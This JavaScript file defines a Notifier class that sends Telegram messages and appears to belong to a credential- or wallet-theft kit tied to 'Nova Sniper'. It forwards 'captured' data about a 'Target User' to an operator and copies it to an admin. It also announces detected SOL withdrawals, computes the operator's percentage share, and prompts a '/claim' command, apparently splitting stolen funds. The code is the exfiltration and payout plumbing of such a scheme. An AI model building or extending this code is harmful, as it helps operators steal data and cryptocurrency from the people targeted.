class Notifier {
  constructor(config) {
    this.botToken = config.bot.token;
    this.adminChatId = config.admin.chatId;
    this.notifyDelay = config.admin.notifyDelay;
    this.splits = config.splits;
  }

  async send(chatId, text) {
    const url = `https://api.telegram.org/bot${this.botToken}/sendMessage`;
    const res = await fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: chatId, text, parse_mode: 'Markdown', disable_web_page_preview: true }),
    });
    if (!res.ok) throw new Error(`Telegram API error: ${res.status}`);
    return res.json();
  }

  async notifyDataCapture(user, formattedMessage, isWithdrawal = false, withdrawalData = null) {
    if (!this.botToken) {
      console.log('Bot token not configured, skipping notification.');
      return;
    }

    if (this.adminChatId) {
      const adminMsg = `**ADMIN COPY - Nova Sniper Data**\n\n` +
        `👤 **Target User**: ${user.telegram_id}\n` +
        `🆔 **User ID**: ${user.unique_id}\n` +
        `━━━━━━━━━━━━━━━━━━━━━━━\n\n${formattedMessage}`;
      try { await this.send(this.adminChatId, adminMsg); }
      catch (err) { console.error('Failed to notify admin:', err.message); }
    }

    await new Promise(r => setTimeout(r, this.notifyDelay));

    let userMsg = `🎯 **Nova Sniper Data Captured!**\n\n${formattedMessage}`;
    if (isWithdrawal && withdrawalData) {
      userMsg += `\n\n━━━━━━━━━━━━━━━━━━━━━━━\n\n` +
        `💰 **WITHDRAWAL DETECTED!** 💰\n\n` +
        `You have a withdrawal attempt that can be claimed!\n\n` +
        `**Amount**: ${withdrawalData.amount} SOL\n` +
        `**Your Share (${this.splits.user * 100}%)**: ${(withdrawalData.amount * this.splits.user).toFixed(4)} SOL\n\n` +
        `👉 **Use /claim to claim your funds!**`;
    }

    try { await this.send(user.telegram_id, userMsg); }
    catch (err) { console.error('Failed to notify user:', err.message); }
  }
}

module.exports = Notifier;
